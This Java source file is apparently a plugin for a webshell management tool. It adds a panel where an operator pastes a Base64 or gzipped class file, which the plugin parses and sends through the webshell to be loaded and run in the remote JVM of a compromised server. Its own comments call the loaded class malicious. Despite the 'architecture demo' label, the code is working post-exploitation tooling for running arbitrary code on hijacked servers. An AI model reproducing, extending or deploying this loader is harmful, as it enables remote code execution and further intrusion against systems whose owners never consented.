package shells.plugins.java;

import core.Encoding;
import core.annotation.PluginAnnotation;
import core.imp.Plugin;
import core.imp.Payload;
import core.shell.ShellEntity;
import core.ui.component.RTextArea;
import core.ui.component.dialog.GOptionPane;
import util.Log;
import util.automaticBindClick;
import util.http.ReqParameter;

import javax.swing.*;
import java.awt.*;
import java.awt.event.ActionEvent;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.DataInputStream;
import java.io.IOException;
import java.lang.reflect.Method;
import java.util.Base64;
import java.util.zip.GZIPInputStream;

@PluginAnnotation(
        payloadName = "JavaDynamicPayload",
        Name = "Base64ClassLoader",
        DisplayName = "Base64 Class Loader (Architecture Demo)"
)
public class Base64ClassLoaderPlugin implements Plugin {

    private final JPanel panel = new JPanel(new BorderLayout());
    private final JTextArea base64TextArea = new JTextArea(10, 30);
    private final JButton loadButton = new JButton("Send Class");
    private final RTextArea resultTextArea = new RTextArea();

    private ShellEntity shellEntity;
    private Payload payload;
    private Encoding encoding;

    public Base64ClassLoaderPlugin() {
        resultTextArea.append("[*] Base64 Class Loader (architecture demo)\n");

        JPanel top = new JPanel(new BorderLayout());
        top.add(new JLabel("Base64 Encoded Class:"), BorderLayout.NORTH);
        top.add(new JScrollPane(base64TextArea), BorderLayout.CENTER);
        top.add(loadButton, BorderLayout.SOUTH);

        panel.add(top, BorderLayout.NORTH);
        panel.add(new JScrollPane(resultTextArea), BorderLayout.CENTER);

        loadButton.addActionListener(this::onSend);
    }

    @Override
    public void init(ShellEntity shellEntity) {
        this.shellEntity = shellEntity;
        this.payload = shellEntity.getPayloadModule();
        this.encoding = Encoding.getEncoding(shellEntity);
        automaticBindClick.bindJButtonClick(this, this);
    }

    @Override
    public JPanel getView() {
        return panel;
    }

    /**
     * 核心逻辑（示意版）
     */
    private void onSend(ActionEvent e) {
        try {
            String input = base64TextArea.getText().trim();
            if (input.isEmpty()) {
                GOptionPane.showMessageDialog(panel, "Base64 is empty", "Error", 2);
                return;
            }

            // Base64 → bytes
            byte[] classBytes = Base64.getDecoder().decode(input);

            //  自动识别 gzip
            if (isGzip(classBytes)) {
                classBytes = gunzip(classBytes);
                resultTextArea.append("[*] GZIP detected and decompressed\n");
            }

            // 校验是否 class 文件
            if (!isClassFile(classBytes)) {
                resultTextArea.append("[-] Not a valid .class file\n");
                return;
            }

            // 解析 class 内部真实类名
            String remoteClassName = parseClassName(classBytes);

            resultTextArea.append("[*] Parsed remoteClassName: " + remoteClassName + "\n");
            resultTextArea.append("[*] Class bytes size: " + classBytes.length + "\n");

            /*
             * ==============================
             * 这里是载入并触发恶意类的行为
             * ==============================
             *
             * 首先：通过 payload.include 加载恶意类
             * 然后：通过 evalFunc 触发其方法（如 run）
             */
            payload.include(remoteClassName, classBytes);  // 将类加载到远端 JVM

          
 
            payload.evalFunc(remoteClassName, "run", new ReqParameter());  

            resultTextArea.append("[+] Class bytes loaded and 'run' method executed.\n");

        } catch (Throwable ex) {
            Log.error(ex);
            resultTextArea.append("[-] Error: " + ex.getMessage() + "\n");
        }
    }


    private boolean isGzip(byte[] data) {
        return data.length > 2
                && data[0] == 0x1F
                && data[1] == (byte) 0x8B;
    }

    private boolean isClassFile(byte[] data) {
        return data.length > 4
                && data[0] == (byte) 0xCA
                && data[1] == (byte) 0xFE
                && data[2] == (byte) 0xBA
                && data[3] == (byte) 0xBE;
    }

    /**
     * Java 8 兼容的 GZIP 解压
     */
    private byte[] gunzip(byte[] gzip) throws IOException {
        ByteArrayInputStream bis = new ByteArrayInputStream(gzip);
        GZIPInputStream gis = null;
        ByteArrayOutputStream out = new ByteArrayOutputStream();

        try {
            gis = new GZIPInputStream(bis);
            byte[] buf = new byte[4096];
            int len;
            while ((len = gis.read(buf)) != -1) {
                out.write(buf, 0, len);
            }
            return out.toByteArray();
        } finally {
            try {
                if (gis != null) gis.close();
            } catch (IOException ignored) {
            }
            try {
                out.close();
            } catch (IOException ignored) {
            }
        }
    }


    private String parseClassName(byte[] classBytes) throws IOException {
        DataInputStream in = new DataInputStream(new ByteArrayInputStream(classBytes));

        in.readInt();              // CAFEBABE
        in.readUnsignedShort();    // minor
        in.readUnsignedShort();    // major

        int cpCount = in.readUnsignedShort();
        Object[] cp = new Object[cpCount];

        for (int i = 1; i < cpCount; i++) {
            int tag = in.readUnsignedByte();
            switch (tag) {
                case 1: // UTF8
                    cp[i] = in.readUTF();
                    break;
                case 7: // Class
                    cp[i] = in.readUnsignedShort();
                    break;
                case 5:
                case 6:
                    in.readLong();
                    i++; // 占两个索引
                    break;
                case 3:
                case 4:
                    in.readInt();
                    break;
                case 8:
                    in.readUnsignedShort();
                    break;
                case 9:
                case 10:
                case 11:
                case 12:
                    in.readUnsignedShort();
                    in.readUnsignedShort();
                    break;
                default:
                    throw new IOException("Unknown constant pool tag: " + tag);
            }
        }

        in.readUnsignedShort(); // access_flags
        int thisClassIndex = in.readUnsignedShort();
        int nameIndex = (Integer) cp[thisClassIndex];
        String internalName = (String) cp[nameIndex];

        return internalName.replace('/', '.');
    }
}
